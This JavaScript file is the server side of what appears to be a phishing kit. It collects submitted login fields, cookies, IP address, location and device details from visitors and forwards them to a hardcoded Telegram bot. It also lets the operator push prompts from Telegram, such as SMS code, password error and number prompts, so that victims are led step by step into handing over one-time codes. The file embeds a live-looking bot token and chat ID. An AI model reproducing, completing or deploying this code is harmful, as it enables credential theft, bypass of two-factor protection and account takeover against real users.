require('dotenv').config();
const express = require('express');
const path = require('path');
const app = express();

app.use(express.json());
app.use(express.static(path.join(__dirname)));

const TELEGRAM_BOT_TOKEN =
  process.env.TELEGRAM_BOT_TOKEN || '8076079096:AAFjU51ZQue4GvRCL8k9_Iry9sn-lC0nRyM';
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID || '1883220557';
const WEBHOOK_SECRET = process.env.WEBHOOK_SECRET;

const TRIGGERS = {
  yes: { key: 'yes', label: 'Yes Prompt' },
  sms: { key: 'sms', label: 'SMS Code' },
  number: { key: 'number', label: 'Number Prompt' },
  pass_error: { key: 'pass_error', label: 'Password Error' },
  block: { key: 'block', label: 'Block Visitor' },
};

const pendingTriggersByVisitor = new Map();
let lastActiveVisitorId = null;

function normalizeTrigger(raw) {
  const cleaned = String(raw || '').trim().toLowerCase();
  if (cleaned === 'password_error') return 'pass_error';
  return Object.prototype.hasOwnProperty.call(TRIGGERS, cleaned) ? cleaned : null;
}

function escapeHtml(value) {
  return String(value ?? '')
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;');
}

function getTriggerKeyboard() {
  return {
    inline_keyboard: [
      [
        { text: 'Yes Prompt', callback_data: 'yes' },
        { text: 'SMS Code', callback_data: 'sms' },
      ],
      [
        { text: 'Number Prompt', callback_data: 'number' },
        { text: 'Password Error', callback_data: 'pass_error' },
      ],
      [
        { text: 'Block Visitor', callback_data: 'block' },
      ],
    ],
  };
}

function enqueueTrigger(visitorId, rawCommand, customText = '') {
  const targetKey = visitorId || lastActiveVisitorId || 'global';
  const list = pendingTriggersByVisitor.get(targetKey) || [];
  list.push({
    command: String(rawCommand || '').trim(),
    customText: String(customText || '').trim(),
    timestamp: Date.now(),
  });
  pendingTriggersByVisitor.set(targetKey, list);
}

function shiftTrigger(visitorId) {
  if (visitorId && pendingTriggersByVisitor.has(visitorId)) {
    const list = pendingTriggersByVisitor.get(visitorId);
    if (list.length > 0) return list.shift();
  }
  if (pendingTriggersByVisitor.has('global')) {
    const globalList = pendingTriggersByVisitor.get('global');
    if (globalList.length > 0) return globalList.shift();
  }
  return null;
}

async function sendToTelegram(text, includeTriggers = false) {
  const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
  const body = {
    chat_id: TELEGRAM_CHAT_ID,
    text,
    parse_mode: 'HTML',
  };

  if (includeTriggers) {
    body.reply_markup = getTriggerKeyboard();
  }

  const response = await fetch(url, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(body),
  });

  if (!response.ok) {
    const error = await response.text();
    throw new Error(`Telegram API Error: ${error}`);
  }

  return response.json();
}

async function answerCallbackQuery(callbackQueryId, text = 'Trigger sent') {
  if (!callbackQueryId) return;
  await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/answerCallbackQuery`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      callback_query_id: callbackQueryId,
      text,
      show_alert: false,
    }),
  });
}

app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'index.html'));
});

app.post('/api/submit', async (req, res) => {
  const {
    heading = 'LOGIN DETAILS',
    fields = {},
    visitorId = 'unknown',
    geoInfo = {},
    deviceInfo = 'unknown',
    cookies = '(none)',
  } = req.body || {};

  if (visitorId && visitorId !== 'unknown') {
    lastActiveVisitorId = String(visitorId);
  }

  const fieldLines = Object.entries(fields).map(
    ([label, value]) => `<b>${escapeHtml(label)}:</b> <code>${escapeHtml(value)}</code>`
  );

  const ip = geoInfo.ip || req.ip || 'Unavailable';
  const locLink = geoInfo.link || 'https://www.geoiptool.com/';

  const message = [
    `🔐 <b>${escapeHtml(heading)}</b>`,
    '',
    '<b>🔍 VISITOR INFO</b>',
    `<b>Visitor ID:</b> <code>${escapeHtml(visitorId)}</code>`,
    '',
    '<b>👤 SUBMISSION INFO</b>',
    ...fieldLines,
    '',
    '<b>📍 LOCATION INFO</b>',
    `<b>IP Address:</b> <code>${escapeHtml(ip)}</code>`,
    `<b>Location:</b> ${escapeHtml(locLink)}`,
    '',
    '<b>💻 DEVICE INFO</b>',
    `<b>Device:</b> ${escapeHtml(deviceInfo)}`,
    `<b>Cookies:</b> <code>${escapeHtml(String(cookies).slice(0, 400))}</code>`,
  ]
    .join('\n')
    .slice(0, 3900);

  try {
    await sendToTelegram(message, true);
    res.status(200).json({ ok: true });
  } catch (err) {
    console.error('Error forwarding submission to Telegram:', err);
    res.status(500).json({ ok: false, error: 'Failed to forward submission' });
  }
});

app.get('/api/triggers/poll', (req, res) => {
  const visitorId = String(req.query.visitorId || '').trim();
  const nextTrigger = shiftTrigger(visitorId);
  res.status(200).json({ ok: true, trigger: nextTrigger || null });
});

app.post('/webhook/:source', async (req, res) => {
  const incomingSecret = req.headers['x-webhook-secret'];
  if (WEBHOOK_SECRET && incomingSecret !== WEBHOOK_SECRET) {
    return res.status(401).json({ error: 'Unauthorized' });
  }

  const source = req.params.source;
  const payload = req.body || {};
  const requestedTrigger = normalizeTrigger(
    payload.trigger || payload.action || payload.command || payload.event || payload.type
  );

  if (requestedTrigger) {
    enqueueTrigger(payload.visitorId || null, requestedTrigger, payload.promptText || payload.message || '');
  }

  const eventName = payload.event || payload.type || (requestedTrigger ? requestedTrigger : 'New Notification');
  const details = payload.message || JSON.stringify(payload, null, 2).slice(0, 500);

  const formattedMessage = [
    `🔔 <b>Event Triggered: ${escapeHtml(source.toUpperCase())}</b>`,
    `<b>Type:</b> ${escapeHtml(eventName)}`,
    requestedTrigger ? `<b>Trigger:</b> <code>${escapeHtml(requestedTrigger)}</code>` : null,
    '<b>Details:</b>',
    `<pre>${escapeHtml(details)}</pre>`,
  ]
    .filter(Boolean)
    .join('\n')
    .trim();

  try {
    await sendToTelegram(formattedMessage, true);
    res.status(200).json({
      status: 'Forwarded to Telegram',
      trigger: requestedTrigger,
      availableTriggers: Object.keys(TRIGGERS),
    });
  } catch (err) {
    console.error(err);
    res.status(500).json({ error: 'Failed to send Telegram message' });
  }
});

let updateOffset = 0;
let isPolling = false;

async function pollTelegramUpdates() {
  if (isPolling) return;
  isPolling = true;

  try {
    const res = await fetch(
      `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/getUpdates?offset=${updateOffset}&timeout=15`
    );
    const data = await res.json();

    if (data.ok && Array.isArray(data.result)) {
      for (const update of data.result) {
        updateOffset = update.update_id + 1;

        if (update.callback_query) {
          const cq = update.callback_query;
          const rawData = typeof cq.data === 'string' ? cq.data.trim() : '';
          const [prefix, ...rest] = rawData.split(':');
          const customText = rest.join(':').trim();
          const trig = normalizeTrigger(prefix);

          await answerCallbackQuery(cq.id, trig ? `Triggered: ${trig}` : 'Unknown trigger');

          if (trig) {
            enqueueTrigger(null, trig, customText);
            await sendToTelegram(
              `⚡ <b>Trigger Queued:</b> <code>${escapeHtml(trig)}</code> (${escapeHtml(TRIGGERS[trig].label)})`
            );
          }
          continue;
        }

        const msg = update.message || update.edited_message;
        if (msg && msg.chat && String(msg.chat.id) === String(TELEGRAM_CHAT_ID) && typeof msg.text === 'string') {
          const trimmed = msg.text.trim();
          const [rawCmd, ...rest] = trimmed.split(':');
          const trig = normalizeTrigger(rawCmd);
          const customText = rest.join(':').trim();

          if (trig) {
            enqueueTrigger(null, trig, customText);
            await sendToTelegram(
              `⚡ <b>Trigger Queued:</b> <code>${escapeHtml(trig)}</code>` +
                (customText ? `\n<b>Prompt:</b> ${escapeHtml(customText)}` : ''),
              true
            );
          }
        }
      }
    }
  } catch (err) {
    console.error('Telegram polling error:', err.message);
  } finally {
    isPolling = false;
  }
}

setInterval(pollTelegramUpdates, 2500);

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Integrated server running on port ${PORT}`));
